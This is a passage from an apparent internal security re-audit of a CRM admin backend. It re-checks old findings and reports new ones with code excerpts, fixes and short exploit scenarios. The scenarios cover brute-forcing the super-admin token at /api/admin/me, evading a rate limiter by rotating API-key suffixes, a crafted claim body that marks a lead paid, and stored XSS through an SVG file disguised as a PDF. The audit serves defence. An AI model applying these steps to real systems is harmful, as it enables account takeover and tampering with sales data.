              hc_data = $3::jsonb || CASE WHEN hc_data ? 'form_extra' THEN jsonb_build_object('form_extra', hc_data->'form_extra') ELSE '{}'::jsonb END,
              hc_status = 'done', updated_at = now()
        WHERE phone = $1`,
```
`admin.js:3380–3384`, `/leads/:phone/converted`, which still checks no role or owner:
```js
    const { rows } = await query(
      `UPDATE leads SET converted = $2, updated_at = now() WHERE phone = $1
       RETURNING fbc, fbp, application_event_id`,
      [phone, converted],
    )
```
`LEAD_CONVERTED` (`admin.js:1389`) still starts with `converted IS TRUE OR …`. So a setter's `converted:true`
counts everywhere as a sale with no admin approval, and `/hc` on an approved sale wipes `status:'paid'`. That
un-converts the sale and removes it from `/api/converted/v1` (`converted-api.js:81–84` requires
`hc_data->>'status' = 'paid'` and `conv_approved_at`).

**V2#7.** `admin.js:4013–4042`:
```js
adminRouter.post('/caller/lead', ah(async (req, res) => {
  if (req.role !== 'staff') return res.status(403).json({ error: 'setters only' })
  ...
     ON CONFLICT (phone) DO UPDATE
        SET name             = COALESCE(NULLIF(EXCLUDED.name,''), leads.name),
            assigned_user_id = EXCLUDED.assigned_user_id,
            assigned_at      = now(),
```
Since 3e7a26d the product added `/caller/claim/:phone` and `/caller/claim-mine/:phone` (`admin.js:5413`), so a
lead belonging to someone else needs a manager's approval. `/caller/lead` is still in `STAFF_ALLOW`
(`admin.js:311`), and any setter or coach can still call it directly to take any lead, booked or coach-held,
with no approval. Severity is unchanged at medium. The fix is to refuse it when the phone already exists and
send that case to `/caller/claim`.

---

### New findings

#### A-N26-1: Super-admin sign-in (`ADMIN_TOKEN` typed at `/me`) has no rate limit, so the admin password can be guessed online without limit, and every miss writes an audit row
**Severity: high.** It falls to low if `ADMIN_TOKEN` is a long random string. The prior audit measured it live at **13 characters**.

**What's wrong**
- The super admin signs in by typing `ADMIN_TOKEN` into a box labelled "Enter the admin password to continue."
  (`admin-frontend/src/admin/Admin.jsx:903`). The frontend then calls `GET /api/admin/me` with it as the bearer token.
- `/me` is exempt from `adminAuthLimiter`. There is no other limiter on the `/api/admin` path, and the repo has no nginx `limit_req`.
- The middleware compares the token against `ADMIN_TOKEN` on every request.
- So the master credential is a human-typed password with unlimited, unthrottled online guessing.
  `loginLimiter` (max 10) covers only `/api/admin/login`, which is the staff path.
- The prior audit discussed `/me` only as an oracle for the staff HMAC (C1). The super-admin password itself was
  never raised, and the C1 fix (rotate `STAFF_TOKEN_SECRET`) does not close this hole.

**Code**
`index.js:144–155` (the limiter skip):
```js
  // /me is the session-check the shell fires on every load — including while
  // LOGGED OUT, where it carries no token and keys to the shared office IP. It
  // submits no credential (a logged-out hit just 401s), so it has no brute-force
  // surface worth throttling — ...
  skip: (req) => /^\/api\/admin\/me(\?|$)/.test(req.originalUrl || ''),
```
That comment is wrong. `/me` *is* the super-admin credential check.

`admin.js:227–235`:
```js
adminRouter.use(async (req, res, next) => {
  const token = (req.headers.authorization || '').replace(/^Bearer\s+/i, '')
  if (token === config.adminToken) { req.role = 'admin'; return (await applyActAs(req, res)) && next() }
  const staff = verifyStaffToken(token)
  if (!staff) {
    // /me is what the super-admin sign-in box calls with the typed password
    if (req.path === '/me' && token) auditAdminLoginFailed(req)
    return res.status(401).json({ error: 'unauthorized' })
  }
```
`lib/audit.js:365–371` inserts one `audit_logs` row per failed guess:
```js
export function auditAdminLoginFailed(req) {
  audit({
    userName: 'Unknown', userRole: 'unknown', action: 'Login Failed', category: 'failed', module: 'Authentication',
    description: 'Failed sign-in attempt with a wrong admin password.', ok: false, method: req.method,
    path: '/me', status: 401, ip: ipOf(req), userAgent: req.headers['user-agent'],
  })
}
```

**Exploit**
1. With no account, the attacker sends `GET https://admin.<domain>/api/admin/me` with `Authorization: Bearer <guess>`
   in parallel, using a password dictionary or mangling rules. A 13-character human password is in range.
2. The answer is 401 (wrong) or `{"role":"admin"}` (right). Nothing throttles it.
3. A hit gives the master token: full super-admin, which includes `/api-keys` (minting whole-CRM read keys), all
   user management and Ad Farmer.
4. Side effect: each miss is a DB INSERT into `audit_logs`, so a sustained flood also grows that table without
   bound and competes for the shared pool. The Audit Logs page fills with noise, which hides the attack.

**Fix**
1. Put `/me` back behind an IP-keyed limiter for *failed* requests. Count only 401s that carried a token, so
   logged-out shells (no token) are not counted and the 2026-10-01 lock-out does not come back.
2. Better: move super-admin sign-in to a real `POST /api/admin/admin-login` behind `loginLimiter`, plus an IP
   limiter. That endpoint returns a separate session token, so the raw `ADMIN_TOKEN` is never the browser credential.
3. Rotate `ADMIN_TOKEN` to 64 random characters. Make `requireAdminToken()` refuse anything shorter than 32
   characters.
4. Debounce `auditAdminLoginFailed` per IP, so it writes one row per minute with a count.

#### A-N26-2: `/api/converted/v1` (new) inherits the attacker-keyed external limiter and builds the whole approved-sales list on every call
**Severity: low**

**What's wrong**
- The new approved-conversions API (`converted-api.js`, commit 1847f17) has sound auth:
  - its own `vsl_conv_` prefix, which is part of the hashed key, so a `vsl_ro_` or `vsl_rpt_` key cannot open it and it cannot open them;
  - SHA-256 lookup;
  - revocation honoured;
  - GET only.
- It is mounted on `externalLimiter`, whose key is the last 16 characters of an attacker-supplied header. Unauthenticated
  floods are therefore unlimited, and each request costs one `api_keys` lookup. That is AUTH-12, now on one more path.
- For a key holder, every page request re-reads every approved converted lead with a lateral `call_notes` subquery
  and then slices in JS. A sync client paging 1,000 rows at a time repeats the full scan once per page.

**Code**
`index.js:177, 184`:
```js
  keyGenerator: (req) => String(req.headers['x-api-key'] || req.headers.authorization || '').slice(-16) || ipKeyGenerator(req.ip),
...
app.use('/api/converted/v1', externalLimiter, convertedApiRouter)
```
`converted-api.js:71–86` and `129`:
```js
  const { rows } = await query(
    `SELECT l.phone, l.name, l.email, l.hc_data, hu.name AS coach_name, su.name AS setter_name,
    ...
      ORDER BY (l.hc_data->>'conv_approved_at') ASC, l.phone`, args)
...
  const page = all.slice(offset, offset + limit)
```

**Exploit**
An unauthenticated client rotates the last 16 characters of `X-API-Key: vsl_conv_<junk>` on each request. Each gets a
fresh 120-per-minute bucket, and each costs a DB round trip. This is load only; no data is disclosed.

**Fix**
- Key `externalLimiter` on `ipKeyGenerator(req.ip)` before auth, and on the verified `api_keys.id` after auth.
- Push `limit` and `offset` (and the `from`/`to` filter on the payment day) into SQL.

#### A-N26-3: Role and grant changes take up to 30 s to apply because of `userAccess` caching (informational)
**Severity: low** (hardening)

`admin.js:330–338` caches role and pages for 30 seconds. `PUT /users/:id` and `DELETE /users/:id`
(`admin.js:3220–3317`) never call `_userAccessCache.delete(id)`; only `/me/profile` does (`admin.js:447`). A demoted
or deleted manager therefore keeps `req.role='admin'` for up to 30 seconds after the change. This is minor next to
H4 (tokens never die). Fix it when H4 is fixed: delete the cache entry in every handler that writes `role`,
`pages`, `enabled` or the row.
```js
const _userAccessCache = new Map() // id -> { at, role, pages }
async function userAccess(id) {
  const c = _userAccessCache.get(id)
  if (c && Date.now() - c.at < 30000) return c
```

---

### Areas checked with no issue

- **Key-type separation.**
  - `vsl_ro_` opens only `/api/v1` and MCP (`external.js:122`, `mcp.js:150`).
  - `vsl_rpt_` opens only `/api/report-sheet` (`report-sheet.js:23`).
  - `vsl_conv_` opens only `/api/converted/v1` (`converted-api.js:39`).
  - The prefix is part of the hashed secret, so a key cannot be re-labelled to cross over.
  - All keys are 192-bit random and stored as SHA-256; revocation is honoured.
  - `/api-keys` CRUD is `superAdminOnly` (`admin.js:13980–13998`) and mints only `vsl_ro_` keys.
- **External `/api/v1`.** The table and column allowlist is intact. `pass_salt`/`pass_hash` are hidden, the new
  DB-phase link columns are hidden (`external.js:92, 107`), and it is GET only.
- **MCP `query_table`.** The catalogue is still `public` base tables only. The new `sales.*` and `crm.*` views
  (migrations 0010/0011) are in other schemas and are not reachable. Identifiers come only from the catalogue,
  values are bound, and queries run under `BEGIN READ ONLY` with a 25 s timeout. The new tables (`meet_accounts`,
  `meet_links`, `meet_recordings`, `sms_*`, `tm_*`) hold no credentials: `meet_accounts` holds only
  `google_email`, and the Meet service-account key comes from env. The MCP auth (key or OAuth access token,
  revocation-checked) is unchanged and correct.
- **OAuth.** PKCE S256, exact `redirect_uri` match, single-use 5-minute codes bound to the client, and escaped hidden
  fields are unchanged. The authorize key form cannot be brute-forced (192-bit keys).
- **NADI** (`nadi.js`). Keys of at least 32 characters, `timingSafeEqual` over all keys with no early exit, a
  limiter keyed on the hash of the presented key, a concurrency gate, GET only.
- **Push routes** (`routes/push.js`). Every route uses `req.userId` (or 0 for the super admin) and is reachable only
  after auth. `/push/key` exposes only the public key. `/subscribe` enforces `https://` endpoints.
- **New staff-reachable routes since 3e7a26d.**
  - `/meet/lead/:phone(/link|/own-link)` is in `STAFF_ALLOW` and checks `mayTouch` (coach of that lead, or manager) (`meet.js:49, 95, 113, 143`).
  - `/meet/accounts/*` writes, `/unmatched`, `/recordings/*` and `/sync` are `mustManage`, and they are not in `STAFF_ALLOW` anyway.
  - `/lead-forms` POST, `/scripts` POST, `/holidays` POST, `/conversions/details` and `/conversions/reject` check `req.role === 'admin'`.
  - `/caller/claim-mine/:phone` creates only a pending request, which needs a manager to approve.
  - `/hc-live` and `/sales-today-extras` are not in `STAFF_ALLOW`.
  - `/call-audit/*` has its own server-side page-grant gate (`call-audit.js:25–30`). That is the right pattern, and
    it should be copied to the core routes for H3.
- **Act-as** (`admin.js:198–221`). Unchanged and correct: admin only, GET/HEAD only, targets must all be setters or
  all coaches.
- **`rb_viewer` allowlist** (`admin.js:343–348`). Unchanged and applied before `STAFF_ALLOW`.
- **Password hashing.** scrypt with a 16-byte random salt and a 64-byte key (`admin.js:3083–3087`). The algorithm is
  fine; the weakness is the 4-character minimum (AUTH-11).
- **`trust proxy 1`** is still set (`index.js:73`), so `req.ip` is the real client.

### Could not check

- The live values of `STAFF_TOKEN_SECRET` and `ADMIN_TOKEN`: whether C1 was closed by rotation, and the real entropy
  of `ADMIN_TOKEN` for A-N26-1. No access to prod `.env`, by the rules of this audit.
- Whether prod nginx now adds any `limit_req` in front of `/api/admin/me`, `/af/api/session` or `/api/mcp/oauth/*`.
  The repo has no admin nginx config (only `deploy/nginx/1to1consult.myhealthschool.in.conf`).

---

## B-B. B — Core data layer, part 1 (admin.js 1–7000)

## B — admin-backend/src/routes/admin.js, lines 1–7000 (core data layer, first half) — re-audit 26 Nov 2026

Code: read-only clone of `main` at **652b437** (`scratchpad/audit-main`). Static reading only, no DB / network.
Line numbers below are the CURRENT file (13,998 lines). Old findings were mapped by route / function name.

### Files read
- `admin-backend/src/routes/admin.js` lines 1–7106 read completely. Lines 148–354 (token, login, auth middleware, act-as,
  STAFF_ALLOW, RB_VIEWER_ALLOW) read only for context — the auth reviewer owns them.
- Spot reads outside the range, only to confirm helpers my handlers call: `cleanFormExtra` (7449–7461),
  `NO_LIVE_OWNER` (7597), `SALE_LOCKED_SQL` / `saleLocked` (12911–12915) and its callers (12159, 12661, 12702, 13165),
  `superAdminOnly` (13980).
- `git diff 3e7a26d main -- admin-backend/src/routes/admin.js` (1213+/155−), every hunk that lands in 1–7106.
- `admin-backend/src/index.js` mount line (170) and `admin-frontend/src/admin/adminApi.js` (callers of /leads, /converted, /hc, /leads/delete).

### Context every finding depends on (unchanged since 3e7a26d)
- Auth middleware `admin.js:227–245`: `ELEVATED_ROLES` (manager, assistant_manager, team_leader, org-role `admin`) → `req.role='admin'`;
  setters (`telecaller`) and coaches (`health_coach`) → `req.role='staff'`, limited to `STAFF_ALLOW` (`admin.js:259–326`, check at 351–353).
- `req.pages` (All Controls grant) is still assigned only at 217 / 239 and never read by any handler in admin.js
  (`grep req.pages` → 2 hits, both assignments). Only `canViewAudit` (cron-jobs, 369/374/379) and `superAdminOnly` (13980, out of range) gate beyond role.
- No commit in 3e7a26d..652b437 is a security fix for this area; the 44 commits are feature / speed work.

---

### Prior findings re-check

| ID | Old severity (after verification) | Status | Evidence (current code) |
|---|---|---|---|
| B1-1 GET /leads dumps whole table to any setter/coach | high → **medium** (V2 #6) | **OPEN** | `admin.js:269` `/^\/leads$/,` still in STAFF_ALLOW; handler `2757–2925` has no `req.role` check and no owner filter; `2925` `if (!paged) return res.json(shaped)   // legacy shape for full-list callers` — unbounded when `limit` is omitted, still fires `backfillPayPhones(rows)` (2924). |
| B1-2 POST /leads/:phone/converted by any staff (skips approval, ₹29,000 CAPI Purchase) | high (V2 #5, = H6) | **OPEN** | STAFF_ALLOW `271` `/^\/leads\/[^/]+\/converted$/,`; handler `3362–3402` unchanged: only gate is `if (chk.rows[0].hc_user_id == null)` (3376), then `UPDATE leads SET converted = $2 ... WHERE phone = $1` (3381) and `sendCapiEvent({ event_name: 'Purchase', ... value: 29000, currency: 'INR' })` (3393–3399). |
| B1-3 POST /leads/:phone/hc overwrites any lead's coach form | high (V2 #5, = H6) | **OPEN** (impact grew) | STAFF_ALLOW `270`; handler `3320–3346`. The only change keeps `form_extra`: `hc_data = $3::jsonb \|\| CASE WHEN hc_data ? 'form_extra' THEN jsonb_build_object('form_extra', hc_data->'form_extra') ELSE '{}'::jsonb END, hc_status = 'done'` (3339–3340). `status`, `paid_amount`, `payment_date`, `conv_pending`, `conv_approved_*`, `showup`, `consult_date`, `level`, payment entries are still wiped, no role / owner check. New: this route ignores the 2026-11-23 "approved sale is locked" rule (`SALE_LOCKED_SQL`, enforced at 4641, 12159, 12661, 13165 but not here), so a setter can erase a sale an admin already approved and locked. |
| B1-4 POST /caller/lead takes over any existing lead | high → **medium** (V2 #7) | **OPEN** | `4013–4042` unchanged: `if (req.role !== 'staff')` (4014, coaches pass), then `ON CONFLICT (phone) DO UPDATE SET ... assigned_user_id = EXCLUDED.assigned_user_id` (4032–4035) with no `claimBlock()`, no `LEAD_APPT_FIXED` and no coach-held guard. The later "It's mine" / Lead Claims approval flow (5379–5621) is bypassed entirely by this route. Extra chain: a **coach** who takes a booked, not-yet-coached lead this way can then `POST /caller/hc-send/<phone> {coachId:<self>}` (5286–5310; `hcSendLead` only checks `assigned_user_id = $2`, 5241) and hand the 1:1 to themselves. |
| B1-5 Elevated roles have full user-management / bulk-delete regardless of page grant (= H3) | high (V2 #2) | **OPEN** | `GET /users` 3155–3163, `POST /users` 3179–3218, `PUT /users/:id` 3220–3277 (password reset at 3254–3259), `POST /users/:id/enabled` 3281–3291, `POST /users/:id/photo` 3296–3308, `DELETE /users/:id` 3310–3317, `POST /leads/delete` 2998–3015 — none checks anything (no `req.role`, no `req.pages`, no "not above your own role"). New approval routes added since (`/lead-claims/:id/decide` "It's mine" path 5522–5552, which reassigns a lead and rewrites every booking note's `caller_id`) also accept any elevated role (`if (req.role !== 'admin')`, 5491). |
| B1-6 Lead owner can rewrite other setters' call notes | medium | **OPEN** | `4498–4509`: `UPDATE call_notes SET ... outcome = $5, ... appt_dt = $19 ... WHERE id = $1 AND lead_phone = $2` — still no `caller_id` check. |
| B1-7 Setter flips own lead to "Payment success" with no evidence | medium | **OPEN** | `4651–4661`: `const onlinePaid = b.onlinePaid === true \|\| ...` → `UPDATE leads SET paid = true, paid_at = COALESCE(paid_at, now()), payment_status = 'success'` — unchanged; also reachable through claim replay (see B-N26-1). |
| B1-8 Incoming search returns full rows of any lead, 1-char query, paged | medium | **OPEN** (slightly wider) | `3687–3733`: `scope=all` still accepts any non-empty `q`, `limit` up to 200 (`CALLER_MAX_PAGE_SIZE`, 3615), unbounded `offset`, returns `CALLER_LEAD_COLS` (3590–3597: `hc_data`, `payment_phone`, `rzp_order_id`, `landing_page_url` …). Since 3e7a26d it also returns `booker_name`, `credit_other` and a `stage` text incl. the coach's name (3711–3724). |
| B1-9 Weak self-service credential rules | low | **OPEN** | `456` `if (next.length < 4)`; `3190` / `3229` `password.length < 4`; `/me/profile` still changes the sign-in email without the current password (437–446: `UPDATE users SET name = $2, phone = $3, email = COALESCE($4, email)`); `461` `if (curHash !== u.pass_hash)` (non-constant-time). |
| B1-10 PUT /users/:id nulls `role` when omitted | low | **OPEN** | `3146` `role: s(body.role)` → null when missing; `3246` `const profile = \`role=$4, email=$5, department=$6, manager=$7, ...` writes it unconditionally (only `pages` and `seniority` got keep-if-absent logic). |
| B1-11 Meta Graph path built from unvalidated ids | low | **OPEN** (+1 instance) | `1190` `const campaignId = String(req.query.campaignId \|\| '').trim()` → `1199` `` new URL(`https://graph.facebook.com/v19.0/${campaignId}/adsets`) ``; same for `adsetId` (1222 → 1231). Additional instance: `/marketing-dashboard?adId=…` / `?campaign=…` → `2013–2014` `campIds = adIdFilter.split(',')…` → `2026` `` new URL(`https://graph.facebook.com/${V}/${base}/insights`) `` (live path when the fact table has no rows). Admin-level callers only. |

Counts: **FIXED 0 · PARTIAL 0 · OPEN 11.**

---

### New findings

#### B-N26-1 — An approved Lead Claim replays a setter-written form that can mark the lead "Payment success"
**Severity: low**

**Description.** `POST /caller/claim/:phone` (staff) stores the setter's whole request body as the claim's `note`, only removing `noteId` / `callId`. When any elevated user approves the claim, the server replays that note through `saveCallNoteRoute` as the setter. The note can carry `onlinePaid: true` (or `offlinePaid: true` with `outcome:'completed'`), which marks the lead paid (B1-7) on a lead the setter did not own when they filed it. The approver is deciding "who owns this lead", not "did this person pay", and the payment flag is not an explicit part of the approval.

**Code.**
`admin-backend/src/routes/admin.js:5387–5396`
```js
  const b = { ...(req.body || {}) }
  delete b.noteId; delete b.callId            // an incoming call: no Tata leg, never an edit in place
  if (!OUTCOMES.includes(String(b.outcome || ''))) return res.status(400).json({ error: 'invalid outcome' })
  await ensureLeadClaims()
  const { rows: [r] } = await query(
    `INSERT INTO lead_claim_requests (lead_phone, setter_id, from_user_id, note) VALUES ($1, $2, $3, $4::jsonb)
```
`admin-backend/src/routes/admin.js:5607`
```js
      await saveCallNoteRoute({ role: 'staff', userId: claim.setter_id, params: { phone: claim.lead_phone }, body: claim.note || {} }, fake)
```
`admin-backend/src/routes/admin.js:4651–4659`
```js
      const onlinePaid = b.onlinePaid === true || String(b.onlinePaid).toLowerCase() === 'true'
      if (onlinePaid) {
        await client.query(
          `UPDATE leads SET
              paid = true,
              paid_at = COALESCE(paid_at, now()),
              payment_status = 'success',
```

**Scenario.** A setter finds an unassigned free lead via Incoming search, posts `/api/admin/caller/claim/<phone>` with `{"outcome":"follow_up","remarks":"x","followUpAt":"<future>","onlinePaid":true}`. A team leader approves the claim on Sales → Requests. The lead moves to the setter and is now `paid=true, payment_status='success'` — it counts as a paid lead in CPL, the Paid/Free split and the setter queue priority, with no payment id.

**Fix.** In `/caller/claim/:phone` whitelist the replayable fields and drop `onlinePaid` / `offlinePaid` (or show them on the approval card and require a separate tick). The root fix is B1-7's: store setter-claimed payments as a distinct unverified status.

---

#### B-N26-2 — Setter-only lead-ownership routes also accept health coaches
**Severity: low**

**Description.** New since 3e7a26d: `POST /caller/claim-mine/:phone` ("It's mine"). Like `/caller/claim` and `/caller/lead`, it gates on `req.role === 'staff'`, which includes every health coach (and any user whose org role is not elevated). An approved "It's mine" moves the lead to the requester **and** re-credits every booking call-note on it (`UPDATE call_notes n SET caller_id = $2`, 5544) — for a coach requester this assigns a setter's booking credit to a coach.

**Code.** `admin-backend/src/routes/admin.js:5413–5414`
```js
adminRouter.post('/caller/claim-mine/:phone', ah(async (req, res) => {
  if (req.role !== 'staff' || !req.userId) return res.status(403).json({ error: 'setters only' })
```
`admin-backend/src/routes/admin.js:5540–5545`
```js
      const { rows: moved } = await client.query(
        `WITH old AS (SELECT id, caller_id FROM call_notes
                       WHERE lead_phone = $1 AND appt_dt IS NOT NULL AND outcome = 'completed'
                         AND caller_id IS DISTINCT FROM $2 FOR UPDATE)
         UPDATE call_notes n SET caller_id = $2 FROM old WHERE n.id = old.id
         RETURNING n.id, old.caller_id AS from_id`, [c.lead_phone, c.setter_id])
```

**Scenario.** A coach files "It's mine" on a lead; a manager approves it without noticing the requester is a coach; the setter's appointment count drops and the coach appears as the booker on the Sales Board / leaderboards. Approval-gated, so integrity only.

**Fix.** Check `req.orgRole === 'telecaller'` in `/caller/lead`, `/caller/claim/:phone`, `/caller/claim-mine/:phone` (and `/caller/hc-send`), and in `/lead-claims/:id/decide` refuse when the claimant is not a setter.

---

(No new critical, high or medium findings in this range. The two biggest live risks in it remain the unfixed B1-2 / B1-3 (H6) and B1-5 (H3).)

### Areas checked with no issue
- **SQL injection.** Every handler in 1–7106 binds request input as parameters. Interpolated fragments are constants or whitelists:
  `tierSql` / `cmpTierSql` (94–140, fixed literals), `mktScopeFor` (1649–1652, filtered to `NON_AD_FUNNELS`), `HEAT`, `OVERALL_STATUS`,
  `BOOKED_SUB`, `PAY_SQL`, `SHOWUP_SQL`, `CALLER_PAGE_WHERE`, `CALLER_SORT_SQL`, `SD_FIELDS`, `CM_COL`, `AUDIENCE_SEGMENTS`, dashboard `MAP`,
  `RV_PAY`, `PAY_PRED`; dates go through `_ymd` or the `asTs` regex (1338–1343); the new `?sort=newest` on `/leads` (2916–2918) only selects
  between two literals; `/caller/queue` `payDayConds` (3925–3937) binds its dates. `\${req.…}` inside SQL appears only at 2916/2918 (safe).
  `LIKE` wildcards in search terms are not escaped — broadens matches, not injection.
- **Removed exposure.** `GET /payments` and `GET /submissions` (old 2853–2881) were deleted.
- **Setter-scoped routes** still scope to `req.userId` / `ownerIdsOf(req)`: `/caller/queue` (non-`scope=all` pages), `/caller/batches`,
  `/caller/state`, `/caller/self-pause`, `/caller/rt-ticket`, `/caller/dial` (4809–4811), `/caller/hangup` (4883), `/caller/reopen` (5657–5669),
  `/caller/note/:phone` ownership guard (4348–4394, incl. the new repeat-lead reclaim path which requires `prev_setter_id = req.userId`),
  `/caller/note/:phone/latest` (5059), `/caller/change-request(s)` (5131–5178), `/caller/hc-noshows`, `/caller/hc-send` (owner check 5241),
  `/caller/lead-claims`, `/caller/lead-history` (4714–4717, payment amount/mode hidden for setters 7017–7018).
- **New code in saveCallNoteRoute:** `form_extra.setter` write (4548–4557) runs after the ownership guard and `cleanFormExtra` whitelists field ids,
  option values and lengths (7449–7461); the cancel path now refuses to wipe an approved sale (`AND NOT ${SALE_LOCKED_SQL()}`, 4641).
- **Approval workflows** `/change-requests/:id/decide` (5631–5650) and `/lead-claims/:id/decide` (5490–5621) are role-gated, single-use
  (`status = 'pending'` + `FOR UPDATE`), and re-check the lead inside the transaction; the claim/"It's mine" request routes only create requests.
- **Act-as** stays GET-only (203–205) and only for setters/coaches (208–210).
- **Admin-only analytics** (`/sales/setter-demographics*`, `/marketing-audience`, `/meta-best-ads`, `/ad-leads`, `/dashboard-leads`,
  `/meta-ads-report`, `/marketing-analysis`, `/lead-timeline`, `/audience-export`, `/double-payments`) either check `req.role` or are outside
  STAFF_ALLOW; row outputs capped (1000–20000). `/audience-export` CSV holds only SHA-256 hashes + fixed segment names.
- **No secrets** in lines 1–7106; Meta tokens are read from env and never returned in responses (error bodies return Meta's message only).
  `USER_SELECT` (3090–3094) excludes `pass_salt` / `pass_hash`.

---

## B-C. C — Core data layer, part 2 + feature routers

## Area C — Core data layer, part 2 + feature routers (re-audit, 26 Nov 2026)

Code: read-only clone of `main` at **652b437**. Static reading only; no network, no DB.
Prior report: `docs/security/2026-11-21-security-audit.md` summary (1–224) and appendix C2-1..C2-11 (1169–1515).

### Files read

Read completely (every line):

- `admin-backend/src/routes/admin.js` lines **7000–13998** (end of file, 13,998 lines). For context, I also read lines 47–370 (tierSql, staff token, `applyActAs`, auth middleware, `STAFF_ALLOW`, `RB_VIEWER_ALLOW`, sub-router mounts), plus the definitions of `LEAD_CONVERTED` (1389) and `convertedSql` (1551).
- `admin-backend/src/routes/chat.js` (512 lines, unchanged since 3e7a26d)
- `admin-backend/src/routes/queries.js` (355, unchanged)
- `admin-backend/src/routes/paysupport.js` (322, unchanged)
- `admin-backend/src/routes/checkins.js` (281, unchanged)
- `admin-backend/src/routes/push.js` (44, unchanged)
- `admin-backend/src/routes/organic.js` (31, unchanged)
- `admin-backend/src/routes/call-audit.js` (247, **new**)
- `admin-backend/src/routes/meet.js` (195, **new**)
- `admin-backend/src/routes/rb-vsl.js` (268, changed)
- `admin-backend/src/routes/tagmango-pages.js` (299, changed)
- `admin-backend/src/routes/report-sheet.js` (36)
- `admin-backend/src/routes/watiWebhook.js` (45)
- `admin-backend/src/routes/leads.js` (141, unchanged)
- `admin-backend/src/routes/slots.js` (260, unchanged)
- `admin-backend/src/routes/payment.js` (497, unchanged)

Supporting reads (partial, to confirm behaviour):

- `admin-backend/src/index.js` lines 1–210 (mounts, limiters) and grep of the rest.
- `admin-backend/src/lib/storage.js` lines 1–183 (only change since 3e7a26d: `requestStreamBufferSize`).
- `admin-backend/src/lib/google-meet.js` (all 185 lines).
- `admin-backend/src/lib/meet-recordings.js` lines 150–298.
- `admin-backend/src/lib/audit.js` lines 376–383 (`canViewAudit`).
- `admin-backend/src/routes/converted-api.js` and `lib/converted-sync.js` (grep for the converted rule).
- `admin-frontend/src/admin/ChatMedia.jsx`, `QueryChat.jsx`, `TeamChat.jsx`, `PaySupport.jsx` and `adminApi.js` (grep for blob/open handling).

**Mounted?** `leadsRouter`, `slotsRouter`, `paymentRouter`, `razorpayWebhook` and `watiWebhook` are **not mounted** in admin-backend. Nothing in `index.js` or `admin.js` imports them. `admin.js:12` imports only the helpers `isoDate`, `isPastSlot` and `slotStartEpoch` from `slots.js`. `report-sheet.js` is mounted at `/api/report-sheet` (`index.js:182`). Every other router in the list is mounted under `adminRouter` (`admin.js:356–364`, plus `registerRbVsl` and `registerTmPages` at 6400/6404), so each sits behind the staff/admin auth middleware and `STAFF_ALLOW`.

Unchanged context that still drives every finding below:
- `ELEVATED_ROLES` (manager, assistant_manager, team_leader, admin) → `req.role = 'admin'`.
- There is no server-side page check in `admin.js`. `grep req.pages routes/admin.js` finds only the two assignments at 217 and 239.
- `applyActAs` swaps `req.userId` on GET/HEAD.

---

### Prior findings re-check

| ID | Old sev. | Status | Evidence (current code) |
|---|---|---|---|
| C2-1 (= H8) Disguised-"PDF" stored XSS in Query / Team chat / Pay Support | high | **OPEN** | See detail 1 below. |
| C2-2 Coach bypasses the conversion-approval gate; wipes an approved sale | medium | **PARTIAL** | See detail 2 below. |
| C2-3 WATI inbox: any setter/coach reads all threads and sends to any number | medium | **OPEN** | See detail 3 below. |
| C2-4 Act-as reads private chats/queries/pay-support and GETs mutate read state | medium | **OPEN** | See detail 4 below. |
| C2-5 "admins only" = every elevated role; no page grant on money/export actions | medium | **OPEN** | See detail 5 below. |
| C2-6 Every coach can read every appointment of any day incl. others' `hc_data` | low | **OPEN — impact grew; re-rate medium** | See detail 6 below. |
| C2-7 Unmounted public routers carry IDOR/payment flaws | low | **OPEN** (still dead code) | See detail 7 below. |
| C2-8 Client-declared MIME stored and served everywhere; public `/media` serves admin uploads inline | low | **OPEN** | See detail 8 below. |
| C2-9 Leave requests in one settings JSON: lost updates, 1000-row truncation | low | **OPEN** | See detail 9 below. |
| C2-10 Push subscriptions: re-own or delete any endpoint | low | **OPEN** | See detail 10 below. |
| C2-11 Pay Support: any staff raises verification for any phone | low | **OPEN** (now also defeats a new control, see C-N26-2) | See detail 11 below. |

**Totals:** FIXED 0 · PARTIAL 1 · OPEN 10.

#### Re-check details

**1. C2-1 (= H8) — OPEN**

`queries.js:41`, `queries.js:48–50` (`chat.js:36,43–45` and `paysupport.js:33,39–42` are identical):
```js
const kindOf = (mime) => (/^image\//.test(mime) ? 'image' : /^audio\//.test(mime) ? 'audio' : /^video\//.test(mime) ? 'video' : 'file')
...
      const mime = f.mimetype || 'application/octet-stream'
      const id = await storeMedia('query', f)
      out.push({ id: Number(id), name: cleanName(f.originalname), mime, size: f.size || f.buffer?.length || 0, kind: kindOf(mime) })
```

`queries.js:327–330` (`chat.js:508–511` and `paysupport.js:318–321` are the same):
```js
  res.setHeader('Content-Disposition', `inline; filename*=UTF-8''${encodeURIComponent(r.name || 'file')}`)
  res.setHeader('Cache-Control', 'private, max-age=3600')
  req.params.id = String(fid)
  return serveMedia(req, res, { allowPrivate: true })
```

`storage.js:112` stores the client MIME (`const mime = file.mimetype || 'application/octet-stream'`). `storage.js:148` streams it back (`s3Stream(req, res, key, { type: mimetype })`).

The frontend is unchanged:
- `QueryChat.jsx:102` builds the blob with the server type.
- `ChatMedia.jsx:44` treats a name ending in `.pdf` as a PDF.
- `ChatMedia.jsx:467` renders `{pdf && <a href={item.url} target="_blank" …>Open</a>}`.

There is still no `nosniff` or CSP anywhere: grep of `deploy/` finds only `Cache-Control` headers.

Pay Support's "images only" check (`paysupport.js:258`, `/^image\//.test(f.mimetype)`) does not help. `image/svg+xml` passes it, and a file named `x.pdf` sent with `Content-Type: image/svg+xml` gets the same "Open" link. Opened in a new tab, the blob is the admin origin rendering an SVG document, so its script runs.

**2. C2-2 — PARTIAL**

**Closed:**
- The no-show wipe of an approved sale is refused. `admin.js:12661–12665`:
  ```js
  if (saleLocked(cur?.hc_status, hd0)) {
    const noShowAsk = b.showup === false || b.showup === 'no' || b.showup === 'false'
    if (noShowAsk || String(hd0.status).toLowerCase() === 'refunded') {
      return res.status(409).json({ error: 'This sale is approved and locked — it can’t be changed.' })
  ```
- Reverting an **approved** sale is refused (`admin.js:12159`, `AND NOT ${SALE_LOCKED_SQL()}`).
- `/status` refuses locked rows (`admin.js:13165`).

**Still open: the approval bypass for a sale that is pending approval.** The server route is still live and still in `STAFF_ALLOW` (`admin.js:304`). Commit d05ef22 removed only the frontend buttons; `adminApi.js:799` still has `hcRevertConversion`. `admin.js:12153–12159`:
```js
    `UPDATE leads
        SET hc_status = NULL, converted = false,
            hc_data = COALESCE(hc_data, '{}'::jsonb) - 'payment_date' - 'conv_pending' - 'conv_reapproval'
                      - 'conv_approved_at' - 'conv_approved_by',
            updated_at = now()
      WHERE phone = $1 AND hc_user_id = $2
